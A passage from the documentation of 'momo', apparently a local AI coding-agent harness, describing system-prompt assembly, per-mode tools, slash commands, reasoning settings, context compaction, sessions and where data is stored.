| `workspace-tools` | How to write a workspace tool momo accepts (`.momo/tools/`): format, categories, rules, testing — see [Workspace tools](#workspace-tools) |

To add a new skill, create a `.md` file in `skills/`. The filename (without extension) is the skill name used in commands.

## Prompt Construction

Each call to the model sends a messages array assembled from three sources: the system prompt, the conversation history, and the tool definitions.

### System prompt

The system message is assembled by `Harness.system_prompt_sections()` (`harness/harness.py`) from parts, in the order the model reads them. Each part is generated for the current mode and **exactly the tools that are on**, so no part names a tool the model can't call:

```
 INPUTS                                  SYSTEM MESSAGE (read top to bottom)
                                        ┌────────────────────────────────┐
 /index on ────────────────────────────▶│ 1 Code index banner       [if] │
                                        │ ------------------------------ │
 mode, roles/<mode>.md, plan ──────────▶│ 2 Role                         │
                                        │ ------------------------------ │
 /cavecat on (not momo) ───────────────▶│ 3 Cavecat                 [if] │
                                        │ ------------------------------ │
 /guides on + AGENTS.md, … ────────────▶│ 4 Project guides          [if] │
                                        │ ------------------------------ │
 /load-skill → skills/<name>.md ───────▶│ 5 Skill: <name>         [each] │
                                        │ ------------------------------ │
                  ┌─ /tool-ref ────────▶│ 6 Tool reference               │
 tools on in this │                     │ ------------------------------ │
 mode (/tools, ───┼─ fetch_url or ─────▶│ 7 Using the internet      [if] │
 /net, /index,    │  web_search on      │ ------------------------------ │
 /run-mode)       │   workdir, date, ──▶│ 8 Environment                  │
                  │   OS, git, /net     │ ------------------------------ │
                  ├─ index on/off ─────▶│ 9 Navigating code              │
                  │                     └────────────────────────────────┘
                  └────────────────────▶ Tool schemas (JSON, sent alongside the prompt)
```

`[if]` parts appear only when their input is on, `[each]` repeats per loaded skill; the `---` lines are the rules that join the parts. When any input changes, the message is rebuilt in place.

| # | Part | Present | Source |
|---|---|---|---|
| 1 | Code index banner | While the code index is on | `_index_banner` in `harness/prompts.py`: one line steering to the `index_*` tools |
| 2 | Role | Always | `roles/<mode>.md` with `{workdir}` filled in; in plan mode also the draft plan, or, while executing, the coder role + plan-execution rules + the live plan with `▶` on the current step |
| 3 | Cavecat | With `/cavecat on`, in every mode but momo | `_cavecat_rules`: plans and tool text (`ask_user`, commit messages, specs in design mode) are compressed, there is no narration between tool calls, and the reply is kept short. See [Cavecat mode](#cavecat-mode) |
| 4 | Project guides | With `/guides on` and a guide file | `AGENTS.md`, `CLAUDE.md`, `MOMO.md`, … from the workdir |
| 5 | Skill: &lt;name&gt; | One per loaded skill | `skills/<name>.md` |
| 6 | Tool reference (N tools) | Always | Generated from the tool schemas; `/tool-ref full\|compact\|minimal` picks the style: `minimal` (the default) only says how to write a call, `compact` adds one line and example per tool |
| 7 | Using the internet | While a net tool (`fetch_url`, `web_search`) is on | `_net_rules`: check versions and APIs rather than recall them, read the project's own manifests first, look up general facts when the topic is recent, you're unsure or the user asks, stop once answered, cite URLs |
| 8 | Environment | Always | `_environment`: working directory, today's date, OS/shell and git branch (when `run_command` is offered), how to run Python when there is no `python` command, and whether internet access is on or off |
| 9 | Navigating code | Always | `_nav_rules`: how to find code with the tools this mode has; with the index on it becomes the index table (`index_search`, `index_callers`, …) |

The parts are joined with `---` rules (the role follows the banner with a blank line only). The Environment part (working directory, date, git state) comes late because it is the part that changes between projects and days: a llama.cpp server that reuses any shared prompt prefix then keeps everything before it cached when you start in another directory or on a new day. On a model with recurrent layers (Ornith, Qwen3.5) the server only resumes from checkpoints at the ends of earlier prompts, so this neither helps nor hurts there. The index banner goes first and the navigation rules last on purpose: a small model weighs the start and end of the prompt most. Cavecat sits right after the role for the same reason. Role text is behaviour; tool usage lives in the generated parts, so the role files carry no tool tables that could go stale.

The system message is rebuilt in place whenever something it depends on changes: the mode, a skill, the guides, the plan, `/cavecat`, or the tool set (`/tools`, `/net`, `/index`, `/run-mode`, `/tool-ref`). Sessions save the active skill list and reconstruct the system prompt from the current files on disk when loaded, so edits to role or skill files take effect on the next load.

### Seeing the system prompt

`/system-prompt` (alias `/prompt`) shows the system prompt of the current mode, split into the parts above. After the parts comes the **tool schemas** entry: the JSON tool definitions the API sends *alongside* the prompt. They count toward the context but aren't part of the prompt text. Every part shows an estimated token count (~4 characters per token, like the CTX popover).

- **TUI:** opens the prompt in `$PAGER` (`less -R` if unset), each part under a `════ <part> (~N tokens) ════` rule. Press `q` to return.
- **Web UI:** View → **System prompt…**, or **View system prompt** in the CTX popover. A side panel shows the mode, the total and one collapsible section per part with the raw text, plus a **Copy** button for the whole prompt. It refreshes while open when the mode, tools, internet access, index or skills change.
- `/system-prompt list` prints the parts and their sizes in the chat.

### Conversation history

User messages, assistant replies, and tool results are appended as the session progresses. Thinking is stored as its own message, just before the assistant message it led to. It never goes to the model as a message of its own. [`/think-history`](#sending-reasoning-back) decides whether it rides along on that assistant message:

```
┌─ user ────────────────────────────────────────────────────────────────┐
│  <message text>                                                       │
└───────────────────────────────────────────────────────────────────────┘
┌─ assistant ───────────────────────────────────────────────────────────┐
│  <text>   +   tool_calls: [{name, arguments}, …]                      │
└───────────────────────────────────────────────────────────────────────┘
┌─ tool ────────────────────────────────────────────────────────────────┐
│  <tool result text>                                                   │
└───────────────────────────────────────────────────────────────────────┘
  thinking: "..."   ← sent back on the next assistant message (/think-history turn|all)
┌─ assistant ───────────────────────────────────────────────────────────┐
│  <text>                                                               │
└───────────────────────────────────────────────────────────────────────┘
┌─ user ────────────────────────────────────────────────────────────────┐
│  <next message>                                                       │
└───────────────────────────────────────────────────────────────────────┘
  ...
```

For Qwen-family models, `<`, `>`, and `&` in tool result content are XML-escaped in the copy sent to the API (unescaped content is kept in the stored history).

### Tool definitions

The set of tools included in the call depends on the current mode:

```
read-only → list_directory  file_info  find_files  read_file
            grep_file  grep_files  grep_extract

code nav  → code_outline  find_symbol  read_symbol  find_references
            file_dependencies          (omitted if tree-sitter is not installed)

/index on → index_search  index_text  index_callers  index_map  index_file
            index_changes  index_status
            replace find_references  file_dependencies
            in every mode that has code nav

design  → read-only + code nav + write_file  ask_user

coding  → all design tools + edit_file  delete_file  move_file
          append_to_file  run_command

chat    → read-only + code nav + ask_user

plan    → investigating: read-only tools + code navigation + run_command  ask_user  create_plan
          executing:     same as coding + complete_step  revise_plan

momo    → same as coding (full tool suite)
```

**What they cost.** Tools are still most of the first request: in coding mode with the index on, about 6,300 of 8,300 tokens (real tokens, as the server's chat template renders the schemas). That was 11,100 before the system prompt stopped repeating the tools (`/tool-ref minimal`, the default: the native schemas carry each tool, and only how to write a call by hand stays) and the longest descriptions were shortened. `/tool-ref compact` brings back one line and example per tool (about 900–2,300 tokens more) for a model that keeps writing calls as text. `python evals/tool_cost.py --host <llama.cpp URL>` prints the schemas, the tool reference and the tool rules per mode, with `--top N` for the most costly tools; without a server it estimates. `/tools discover` lists extension tools instead of declaring them (see [Loading tools on demand](#loading-tools-on-demand)).

Tools you turned off for a mode with `/tools` are removed from that mode's set, see [Turning tools on and off](#turning-tools-on-and-off).

## Slash Commands

Type any command in the input bar:

| Command | Description |
|---|---|
| `/help` | Show all available commands |
| `/code` | Switch to coding mode |
| `/design` | Switch to design mode |
| `/plan` | Switch to plan mode (investigate → plan → approve → execute step by step) |
| `/plan show\|run\|resume\|cancel` | Manage the current plan — see [Plan mode](#plan-mode) |
| `/chat` | Switch to chat mode (read files, ask questions — no file writes) |
| `/momo` | Switch to momo companion mode (full tools; talk to the cat) |
| `/model` | List available models on the current backend |
| `/model <name>` | Switch to a different model |
| `/host` | Show current backend host URL |
| `/host <url>` | Connect to a different backend instance at runtime |
| `/token` | Show whether an auth token is set (masked display) |
| `/token <key>` | Set a Bearer token for authenticated remote hosts (never saved to disk or history) |
| `/clear-token` | Remove the current auth token |
| `/workspace` | Show the current working directory (alias: `/workdir`) |
| `/workspace <path>` | Change the working directory. If the path does not exist, prompts for confirmation before creating it. |
| `/scratch` | Show the model's scratchpad (`.momo/scratch/`): path, size, newest files |
| `/scratch clear` | Delete everything in the scratchpad (asks first) |
| `/think` | Show the thinking level and what the current model takes |
| `/think off\|on\|low\|medium\|high\|xhigh` | Set the model's thinking/reasoning level (saved). See [Thinking level](#thinking-level) |
| `/think-history off\|turn\|all` | Send the model's own reasoning back to it: none, since your last message (default), or every turn (saved). See [Sending reasoning back](#sending-reasoning-back) |
| `/think-keep [off\|lean\|more\|most]` | How much of its earlier reasoning the model gets back: `off` (default) all of it, `lean` its plan steps and closing sentences, `more` (×2) or `most` (×4) a larger share (saved). See [Trimming the reasoning sent back](#trimming-the-reasoning-sent-back) |
| `/cavecat [off\|on]` | Compress plans, tool text and command output, and keep replies short, to save tokens (saved). See [Cavecat mode](#cavecat-mode) |
| `/companion-idle-recap on\|off` | When you've been idle, momo recaps the last turns in its speech bubble (at most once per turn, 5-minute cooldown; lines are kept in the session). Off by default; also `--companion-idle-recap` |
| `/companion-idle-recap <secs>` | How long you must be idle before momo recaps (default 90, also `--companion-idle-recap-secs`) |
| `/tools` | Pick the current mode's tools: a checklist in the TUI, the Tools menu in the web UI — see [Turning tools on and off](#turning-tools-on-and-off) |
| `/tools list` | List the current mode's tools, grouped, and whether each is on |
| `/tools <name>` | Show what a tool does, its parameters, and whether it is on in this mode |
| `/tools <name> [<name>…] on\|off` | Turn tools on or off for the current mode (saved in the session) |
| `/tools on\|off` | Enable or disable tool calls entirely (off = model receives no tool schemas) |
| `/tools reload` | Load your custom tools in `~/.momo-harness/tools/` again — see [Adding a tool](#adding-a-tool) |
| `/tools errors` | Why a custom or workspace tool file did not load, with the traceback |
| `/tools discover [off\|extensions\|all]` | Which tools load on demand: none (the default), custom, workspace and MCP tools, or also rarely needed built-ins — see [Loading tools on demand](#loading-tools-on-demand) |
| `/tools load\|unload <name>…` | Load a listed tool now, or declare it no more (`unload all`: every one) |
| `/tools approve\|deny <name>` | Let a [workspace tool](#workspace-tools) run, or keep it from running |
| `/tools roles\|category\|enable\|disable <name> …` | A workspace tool's roles, category, or on/off for this workspace (saved in `.momo/tools.json`) |
| `/tools check [name]`, `/tools init`, `/tools venv` | Check workspace tools without running them; create `.momo/tools/` with the guide; set up its virtualenv |
| `/system-prompt` | Show the composed system prompt (TUI: `$PAGER`; web: side panel) — alias `/prompt`, see [Seeing the system prompt](#seeing-the-system-prompt) |
| `/system-prompt list` | List the system prompt's parts and their estimated size |
| `/net` | Show internet access state (off / on / local) |
| `/net on\|off` | Allow or block `fetch_url` reaching the public internet (default: off) |
| `/net local` | Also allow localhost and the LAN — see [Internet access](#internet-access) |
| `/net-confirm on\|off` | Ask y/N before each `fetch_url` POST/PUT/PATCH/DELETE (default: on) |
| `/net-max-bytes` | Show the `fetch_url` response size cap |
| `/net-max-bytes <size>` | Set it, in bytes or with a unit: `200000`, `500kb`, `2mb` |
| `/search-sources` | List `web_search` sources and where each comes from — see [Web search](#web-search) |
| `/search-sources suggest [focus]` | Have the model analyse the project (code or not), give its view of what you would look up, and add fitting sources for the session |
| `/search-sources save <name>\|all` | Keep session sources for future sessions |
| `/search-sources rm <name>` | Remove a user or session source |
| `/search-sources reload` | Re-read the source files |
| `/index` | Show the code index: memory against the budget, then its composition per part and per language, with bars like `/context` — see [Code index](#code-index) |
| `/index on\|off` | Index the workdir in memory and give the model the `index_*` tools |
| `/index rebuild` | Forget the index and build it again |
| `/index save\|load` | Write the index to `~/.momo-harness/index/` now, or load the saved one |
| `/index-max-mem <size>` | Memory budget for the index (default `100mb`) |
| `/index-max-files <n>` | Most files the index covers (default `100000`) |
| `/index-workers auto\|<n>` | Processes for a first build or rebuild (default `auto`; `1` = one process) |
| `/index-persist on\|off` | Load the saved index when it starts, save it on exit (default on) |
| `/index-filter` | Show the index filter: which files are indexed, in gitignore syntax |
| `/index-filter add\|remove <pattern>` | Add or remove one filter line (`!pattern` re-includes) |
| `/index-filter edit` | Edit the filter in `$VISUAL`/`$EDITOR` (TUI; in the web UI: View → Code index → Filter…) |
| `/index-filter reset` | Re-create the filter from the project's current `.gitignore` files |
| `/tool-output on\|off` | Show or hide the tool calls pane |
| `/think-output on\|off` | Show or hide model thinking/reasoning blocks (also `Shift+T`) |
| `/markdown on\|off` | Enable or disable markdown rendering for assistant output (also `Shift+M`) |
| `/diff on\|off` | Show or hide colored diffs of file edits (also `Shift+D`) |
| `/diff-style git\|compact` | Choose diff presentation: full `git diff` layout or compact (default) |
| `/list-skills` | List available skills and show which are active |
| `/load-skill <name>` | Append a skill's instructions to the system prompt |
| `/unload-skill <name>` | Remove a skill from the system prompt |
| `/context` | Show context limit and current token usage |
| `/context <n>` | Set an absolute context token limit (e.g. `/context 16384`); minimum 256; clears any percentage scale; kept across restarts unless larger than the model's window |
| `/context <n>%` | Set the context limit as a percentage of the model's native maximum (e.g. `/context 75%`); saved in session and reapplied on model switch |
| `/tool-result` | Show the current tool result character cap |
| `/tool-result <n>` | Set the cap (e.g. `/tool-result 8000`); `0` = unlimited |
| `/run-mode [new\|classic]` | How `run_command` returns output: saved to a log with a view (`new`, default) or all of it (`classic`). See [Command output](#command-output) |
| `/run-output-limit [n\|off]` | Characters in `run_command`'s default view (default off) |
| `/max-output-tokens [n\|off]` | Most tokens one model reply may take, reasoning included (default 25000, saved; `--max-output-tokens N`, 0 = off). A model caught in a repetition loop is cut off there; the harness then retries without thinking. Without a cap, one eval reply ran to 125k tokens and held the turn for 80 minutes |
| `/compact` | Compact context — removes old messages and summarises them with the LLM |
| `/fast-compact` | Compact context without LLM summarisation (instant) |
| `/clear` | Clear conversation history and discard any active plan (removes `.momo/plan.md`, like `/plan cancel`), the compaction summary and the saved copy, so a restart opens it empty |
| `/new` | Save this session and start a new, empty one (same model, host and mode) |
| `/retry` | Re-send your last message, replacing the reply it got. When that reply changed files, asks whether they go back too |
| `/changes` | Open the Changes drawer (web) or overlay (TUI): what momo changed since the last `/keep`, per turn, with diffs. See [Undoing file changes](#undoing-file-changes) |
| `/undo [force] [n]` | Put back the files the last turn changed, or checkpoint `#n` and every later one (asks first). `force` also overwrites files changed since |
| `/undo list` | List the file checkpoints since the last `/keep` |
| `/undo file [force] <path>` | Put one file back as it was at the last `/keep` |
| `/keep` | Accept every file change: undo can't go back past this point |
| `/undo-max [n\|off]` | How many turns of file checkpoints are kept (default 20, saved; `off` = no cap) |
| `/loop-guard [n\|off\|on]` | Repeats of one tool call (or one error) that make a [loop](#loop-guard) (default 3, saved; `--loop-guard`) |
| `/loop-guard resets <n>` | Loop resets per turn before the turn stops (default 2, saved; `0` = stop at the first loop; `--loop-resets`) |
| `/cost` | Show token usage for this session, aggregated by mode and model (in/out/total tokens per combination) |
| `/sessions` | List up to 20 recent sessions with mode and model |
| `/session` | Show the current session file path |
| `/session <name>` | Load a saved session by exact name or partial prefix (e.g. `2026-06-22` matches the first session from that date) |
| `/image-prep [on\|off]` | Shrink (1568 px), turn upright and convert (WebP to PNG) images before they are sent (default on, saved; `--image-prep`). See [Images](#images) |
| `/attach [<path>\|clear]` | Queue a text, PDF or image file for your next message; no path lists the queue (see [Attaching files](#attaching-files)) |
| `/export` | Export the conversation to a Markdown file in the working directory (filename: `conversation-<timestamp>.md`) |
| `/export <filename>` | Export to a specific filename |
| `/export full [filename]` | Export the full log: system prompt, thinking, tool calls with arguments, complete tool results, and the history compaction or a loop reset removed (default filename: `conversation-full-<timestamp>.md`). Secret request headers are masked. Compacted messages are kept in the session file for this, from compactions made after this feature landed |
| `/copy` | Copy the last assistant message to the clipboard (tries `pbcopy`, then `xclip`, then `xsel`) |
| `/copy all` | Copy the full conversation to the clipboard |
| `/ls [path]` | List directory contents directly (no model round-trip) |
| `/read <path> [start] [end]` | Read a file directly, with optional line range |
| `/grep <pattern> [path_or_dir]` | Regex search in a file or across a directory directly |
| `/exit` or `/quit` | Save session and exit |

## Thinking level

`/think` sets how much the model reasons before it answers:

```
/think              # the level, and what the current model takes
/think off          # no reasoning
/think on           # reasoning, at the model's own default effort (the default)
/think low|medium|high|xhigh   # effort level, for models that take one (gpt-oss, Qwen3.8)
```

`minimal` and `max` are accepted too, for templates that use them.

The level is saved in `prefs.json`, and `--think <level>` sets it at startup. In the web UI it is the `THINK` badge in the status bar.

Models differ in what they take, so momo asks the server once per model and sends only what that model understands:

| Backend | How momo finds out | What is sent |
|---|---|---|
| Ollama | `/api/show`: the model's `thinking` capability; effort levels for gpt-oss (its template reads `ThinkLevel`) | `think: true/false`, or `think: "low"\|"medium"\|"high"` |
| llama.cpp | `/props`: whether the chat template uses `enable_thinking`, and the server's `supports_reasoning_effort`. The effort words are read from the template itself | `chat_template_kwargs.enable_thinking`, and `chat_template_kwargs.reasoning_effort` when efforts are supported |

What each model takes differs. Qwen3.5 and Gemma 4 take on/off only. gpt-oss takes low/medium/high. Qwen3.8 takes low/medium/**xhigh**, and its template raises an error for any other word. So momo reads the allowed words from the template (Qwen3.8 lists them in a `not in ('xhigh', 'medium', 'low')` check). When a template doesn't list them, as gpt-oss's doesn't, momo assumes low/medium/high.

- **Your choice is kept when the model can't honour it.** momo sends the nearest level the model takes, and says so. On a tie it goes up, so `high` on Qwen3.8 becomes `Thinking: high → xhigh (… takes low/medium/xhigh)`. On an on/off model any level becomes `on`. Switching to a model that takes the level applies it again.
- **`on` sends no level**, so the model uses its own default (xhigh for Qwen3.8, medium for gpt-oss).
- **gpt-oss can't turn reasoning off**, so `off` sends its lowest level, `low`.
- **A model without thinking gets nothing sent.** It used to receive `think: true` regardless.
- **If the server doesn't say** (an older build, or one still loading), momo sends on/off as before and says so: `the server doesn't say which levels it takes`.
- **It's re-read at every message you send, and on `/think`.** A llama.cpp server relaunched with another model, or one that was still loading when momo started, is picked up without restarting momo.
- **There's no separate reasoning budget.** llama.cpp's `--reasoning-budget` is fixed when the server starts, like the context size, and Ollama has none. `/max-output-tokens` (default 25000) caps reasoning and answer together, per reply.

The startup check reports what the model takes (`thinking: off/on`). The check runs again when you switch model or host.

Compaction summaries and the companion's recaps always ask for no reasoning, whatever the level, and so does the retry after a reply that was cut off. Higher levels produce longer reasoning, which takes time and output tokens, and context too while it is being [sent back](#sending-reasoning-back).

### Sending reasoning back

```
/think-history          # the current setting
/think-history turn     # reasoning since your last message goes back to the model (default)
/think-history all      # reasoning from every turn still in history
/think-history off      # the model never sees its earlier reasoning
```

Saved in `prefs.json`; `--think-history` sets it at startup. In the web UI it is in the `THINK` menu. By default all of it is sent back; [`/think-keep`](#trimming-the-reasoning-sent-back) can send only its decision (its plan steps and closing sentences, more of a longer thought). The transcript keeps it all.

During a tool loop the model reasons, calls a tool, gets the result, and reasons again. Chat templates are written for the model to see its reasoning from the earlier steps of that loop. The templates of the local models show what each expects:

| Model | Earlier reasoning its template shows the model |
|---|---|
| Qwen3.5 | Since the last user message (the current tool loop). Older turns are dropped even when sent |
| Qwen3.8 | Every turn by default (`preserve_thinking`), or only the current one |
| Gemma 4 | Since the last user message; with `preserve_thinking`, also earlier turns' tool calls |

With `off`, the template renders an empty `<think></think>` where the model actually reasoned, so the model looks back on a tool call it apparently made without thinking.

How it is sent:
- The reasoning goes on the assistant message it led to: `reasoning_content` for llama.cpp, `thinking` for Ollama. momo also passes `chat_template_kwargs.preserve_thinking` (`false` for `turn`, `true` for `all`) to templates that read it.
- **Not sent back:** reasoning from a reply that was cut off (`done_reason: length`), and reasoning momo already showed as the answer.
- **Context:** sent reasoning counts toward the context. The CTX breakdown shows it as *Reasoning sent back*; the rest stays *Thinking (not sent)*.
- **Compaction:** with `all`, compaction first stops sending the reasoning of earlier turns ("stopped sending back N earlier reasoning blocks") before it removes any messages. It stays in the transcript.
- **Prompt cache:** llama.cpp can reuse its cache across the tool step, because the prompt now matches what the model generated. Measured on Qwen3.5-9B: 21 instead of 53 prompt tokens re-evaluated per step. That's a small saving, not the reason to use it.

Measured with the code-navigation evals on Qwen3.5-9B (llama.cpp, 13 task/mode pairs × 3 runs per side, clean worktree, 2026-09-30):

| | `off` | `turn` |
|---|---|---|
| Facts in the answers | 101/105 | 100/105 |
| Tool calls | 78 | 58 |
| Runs over their call budget | 14/39 | 6/39 |
| Total time | ~22 min | ~13.5 min |

Accuracy was unchanged, within the noise of 3 runs per task. The gain is efficiency: the model stopped re-planning after each tool result. It made a quarter fewer tool calls and finished in about 40% less time, and the slowest task (blast-radius) went from 117 s and 80 KB of tool output to 39 s and 8 KB. Hence `turn` is the default. `all` hasn't been measured.

### Trimming the reasoning sent back

```
/think-keep             # the current level
/think-keep off         # send it back whole (default)
/think-keep lean        # the plan steps and closing sentences
/think-keep more        # twice as much
/think-keep most        # four times as much
```

With `/think-history` `turn` or `all`, the model re-reads its earlier reasoning on every later request. `/think-keep` sends only where it got to: the plan steps it listed and its closing sentences, with code the tool call repeats replaced by a pointer to the call, and a note saying how much was left out (`harness/think_trim.py`). How much is kept grows with the square root of the thought's length, with a floor: `max(300, 12·√chars)` at `lean`, so 1k chars keep ~380, 10k ~1,200 and 30k ~2,100. A long thought keeps more, but a smaller share, since deliberation grows faster than decisions. Prose is cut only at sentence boundaries, code never; a thought under ~400 chars goes as it is. On recorded sessions `lean` sends a fifth of the reasoning (`more` a third, `most` three fifths), from 93% of thoughts under 500 chars to 9% of those over 8,000. The transcript keeps all of it. The trim is a pure function of the history, so a step's trimmed reasoning is identical on every later request and llama.cpp's prompt cache misses only once per step. A lossless trim (only what the context already holds, and "Let me…" narration) was tried first and took 1–9% off: most reasoning is deliberation full of names and numbers. On Ornith-9B, sending reasoning back made the model reason more (it copies what it sees); the trim made runs 9–22% faster than sending it all, and sending none (`/think-history off`) was faster still. A Qwen3.5 eval favoured sending it back, so measure your own model ([`evals/README.md`](evals/README.md#round-6-a-budget-that-grows-with-the-reasoning-and-think-keep-same-model---suite-cavecat---runs-2-2026-10-26)).

`off` is the default: a small model that loses its earlier conclusions re-derives them each turn, and on Ornith-9B that let it loop on one bug for a whole plan step, reaching opposite verdicts from the same bytes. `lean` was faster on Ornith-9B; `more` (×2) or `most` (×4) leaves a larger model more of its own thinking. It works with or without [cavecat](#cavecat-mode). Saved in `prefs.json`; `--think-keep` sets it at startup. In the web UI it is in the `THINK` menu, under Send reasoning back; the TUI status bar shows `KEEP: <level>` when it isn't `off`.

## Cavecat mode

Cavecat is a nod to [caveman](https://github.com/akramsystems/caveman), the skill that makes a model talk like a caveman to save tokens. Momo is a cat, so here it's cavecat, and it starts from the other end: what gets compressed is mostly what the model writes for itself and for the harness, plus what the harness feeds it. Replies get shorter but **stay plain sentences**, and how the model thinks is never constrained. (The reasoning sent back is trimmed separately, by [`/think-keep`](#trimming-the-reasoning-sent-back).) `/cavecat on` turns on all of it:

- **Plans.** `create_plan` steps are put into the system prompt on every turn of [plan execution](#plan-mode), so a shorter plan saves tokens on every step. `complete_step` summaries and `revise_plan` steps too.
- **Tool text.** `ask_user` questions, commit messages, and the specs written in design mode.
- **Between tool calls.** No narration alongside a call (caveman's "no chatter between tool calls"); what the model found goes in its reply. The nudge that asks a model for text after 10 tool-only calls waits for 20 instead, and no longer asks for a progress line.
- **Command output** ("read less", done by the harness, not the model). In `/run-mode new`, the default view of a `run_command` result collapses runs of redundant lines into a note naming their lines in the saved log: passing test lines (a whole-word `PASS`/`PASSED`/`ok`/`OK` or a check mark, none with an error/fail/warning word), the same line repeated, and lines that differ only in their numbers (counters, timestamps, progress; the first and last stay). Only when it saves at least 10 lines, and only when the result then fits the output limit whole. `tail=`/`grep=` views and `command_output` are never compacted, and `command_output` reaches every collapsed line.
- **The reply**: the result first, then what changed and anything you must decide; no preamble, step-by-step recap or closing offer. Still plain sentences, not caveman.

```
/cavecat            # the current level
/cavecat on         # all of the above
/cavecat off        # as usual (the default)
```

Code, file contents (other than specs), paths, symbols, exact error text, numbers and test names are never compressed. It adds a short **Cavecat** part to the [system prompt](#system-prompt), right after the role, in every mode but momo: the companion keeps its voice.

Saved in `prefs.json`; `--cavecat` sets it at startup. In the web UI it is the `CAVECAT` badge in the status bar, and View → Context. The TUI status bar shows `CAVECAT: <level>` while it's on. `text`, `full` and `lite`, earlier levels, now mean `on`.

**Why thinking is left alone.** The first version compressed thinking at both levels, with rules like "conclusions only" and "don't re-check what is settled". On a 9B model it saved about a fifth of the output tokens on small edits, but on hard edits the model checked its work by tool call instead of by reasoning: up to three times the edits and shell runs after its first edit, scratch scripts, repeated commands. A second version had `full` cut only the narration and ask for full reasoning before an edit and after a failed run. It found no backfire, but no clear saving either: every difference was within the noise between runs, and the 9B mostly ignored the thinking style. So the thinking rule was removed. With it gone, `text` and `full` differed only by the short reply, and since the reply is the largest text share cavecat can reach (about a third of the output on shell tasks), the two became one `on`. The numbers are in [`evals/README.md`](evals/README.md#measuring-cavecat---cavecat), with a short testbench (`--suite cavecat`) to measure your own model.

## Context Management

The harness automatically detects the model's native context window on startup and uses half of it as the working limit (e.g. a 262,144-token model gets a 131,072-token limit). Use `--context N` or `/context N` to override.

At startup the harness checks the server before the first turn, because a restored session and the prefs can be stale:

- **Model.** A llama.cpp server serves one model, so the harness adopts whatever it has loaded. With Ollama, if the saved model is no longer installed, the harness switches to a model Ollama has in memory. If none is in memory, it warns you to pick one with `/model`.
- **Context size.** The limit follows the model's current window. A limit you set yourself (`/context N`, `--context N`) is kept, unless it is larger than the window. Sessions saved before this check existed restore every limit as the model's default.
- **Report.** One startup line shows the model, the window and the compaction point, and lists anything that changed from the saved settings. If the server is unreachable, nothing is changed.

Token usage is estimated at 4 characters per token across the system prompt, messages, tool-call arguments and tool schemas. After each reply the server's own count replaces the estimate.

Compaction fires automatically when token usage exceeds the limit:

0. **Pass 0** — with `/think-history all`, stops sending back the reasoning of earlier turns (it stays in the transcript).
1. **Pass 1** — removes tool-call groups (oldest first): the assistant message that issued tool calls plus all its tool/thinking result messages are removed as a unit until usage drops to the target: the system prompt plus a third of the rest of the limit.
2. **Pass 2** — if still over the target, removes the oldest whole turns.
3. **Pass 3** — if still over, trims the largest remaining tool results to their beginning and end, with a `[… N chars removed by context compaction …]` marker.

The question being worked on and its latest tool calls and results are never removed.

After removing messages, what was dropped is folded into a structured summary at the top of the oldest remaining user message, in a `<context-summary>` block marked as background rather than a new request. A later compaction replaces the block instead of stacking another one. The sections come from two places:

- **From the harness, without the LLM:** the user's requests, verbatim (the first two and the newest, each capped at 300 chars), the files the tools modified, moved, deleted or read, and the last 8 commands with their exit codes. A rerun of the same command keeps the latest result and notes "(failed earlier)". These sections build up across compactions and survive a failed summary.
- **From a one-shot LLM call:** Goal, Constraints & preferences, Progress (Done / In progress / Blocked), Decisions, Failed attempts / gotchas, and Next steps. The summariser gets the previous sections and *updates* them, so it doesn't re-summarise its own summary: it keeps constraints unless the user revoked them and moves finished work to Done. If the reply isn't in that shape (no Goal, or fewer than three of the sections) or the call fails, the previous sections stay and the notice says so.

The summary is capped at a tenth of the context left after the system prompt (between 400 and 2,000 tokens). Past that, long file lists, old commands and old Done bullets are shortened first. Constraints and Next steps are shortened last. During plan execution it also says which step is current; the plan itself is in the system prompt. The summary's parts are saved with the session. A session saved with an older free-text summary keeps that text as "Earlier notes" until the next summary folds it in.

The notice in the chat pane says "summarised N messages" when the LLM summary succeeds, or "removed N messages" if it was skipped or failed.

The system prompt is never removed. Compaction runs on the worker thread — the TUI stays responsive and shows the spinner while the summary is being generated.

Use `/fast-compact` to skip LLM summarisation and compact immediately. It still updates the requests, files and commands.

## Tool Result Cap

By default tool results are passed to the model without truncation. Set a cap to prevent a single large result from consuming the context window:

```
/tool-result          # show current cap (0 = unlimited)
/tool-result 8000     # cap results at 8000 chars
/tool-result 0        # disable cap (unlimited)
```

`run_command` and `command_output` in run mode `new`, `fetch_url` and `web_search` are not cut: they size their own output (see [Command output](#command-output)).

Truncated results are cut at the last line boundary before the cap and display a notice: `... (truncated after N chars of M — use read_file with start_line/end_line for specific sections)` so the model knows more content exists and gets an actionable hint for how to retrieve the rest.

## Sessions

Each session is automatically saved after every assistant response to:

```
~/.momo-harness/sessions/<timestamp>.json
```

Each session stores the model, Ollama host, mode, working directory, context settings, active skills, per-mode tool choices, input history, and the full message history — all restored when the session is reloaded (the auth token is the only thing deliberately left out).

At launch with no `--workspace`, momo reopens the session you were last in, in the workspace you were last in, whatever folder you start it from. A session you cleared with `/clear`, or started with `/new` and never used, opens empty in that workspace; a workspace that no longer exists falls back to the current folder. `--workspace PATH` reopens the last session you used in PATH, or starts an empty one there. Other arguments (`--model`, `--host`, `--mode`, …) don't change what is reopened. `--fresh` reopens nothing: an empty session in `--workspace` or the current folder. Launch never falls back to an older session and its plan; `/session` still opens one on purpose. `/clear` deletes the session's saved conversation and resets everything carried from it: the plan, the compaction summary, the companion's recap lines and an unlocked title. Its settings stay.

A log file (`.log`) is written alongside the JSON, recording every request, response, tool call, and token count in newline-delimited JSON format. Use it to audit what the model did or analyse token usage.

```
/sessions             # list recent sessions with mode and model
/session 2026-06-22   # load by partial prefix
/export               # save the current conversation as a Markdown file
/copy                 # copy the last assistant response to the clipboard
```

## Where momo stores data

Everything momo keeps between runs lives in `~/.momo-harness/`, except what belongs to one workspace, which lives in that workspace's git-ignored [`.momo/` folder](#scratchpad-and-the-momo-folder) (scratchpad, plan file, command logs). Nothing is sent anywhere; deleting `~/.momo-harness/` resets momo completely.

```
~/.momo-harness/
├── prefs.json               # remembered settings
├── sessions/
│   ├── <timestamp>.json     # one conversation
│   └── <timestamp>.log      # its request/tool log (NDJSON)
├── index/<hash>.pickle      # saved code index per workdir (/index save, /index-persist)
├── index/<hash>.filter      # which files that workdir's index covers (/index-filter)
├── runs/<timestamp>/rN.log  # run_command output only when the workdir's .momo/ can't be used
├── checkpoints/<timestamp>/ # file checkpoints, likewise only when .momo/ can't be used
├── search_sources/*.json    # your web_search sources (/search-sources save, or add your own)
├── tools/*.py               # your custom tools (Adding a tool); folder 0700, files 0600
├── workspace-tools-approved.json  # which workspace tools (.momo/tools/) you approved or denied
